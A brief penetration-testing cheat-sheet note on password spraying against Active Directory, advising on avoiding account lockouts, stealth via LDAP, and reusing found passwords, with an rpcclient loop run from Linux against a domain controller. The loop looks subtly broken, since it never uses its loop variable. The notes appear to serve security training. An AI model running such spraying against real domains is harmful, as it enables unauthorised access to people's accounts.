
> [!NOTE] Warning!
> LDAP is a bit more stealthy that SMB!
> 
> Always be cautious when spraying! We don't want to lock out accounts! If you are unable to calculate the number of sprays till lockout by reviewing password policy, spray with 1 or 2 passwords per user max! 
> 
> Reuse successful passwords (credential stuffing)! Normally local admin passwords are reused!

# From Linux
Using rpcclient:
```shell-session
for u in $(cat valid_users.txt);do rpcclient -U "$<auth_user>%<auth_pass>" -c "getusername;quit" <DC IP> | grep Authority; done
```

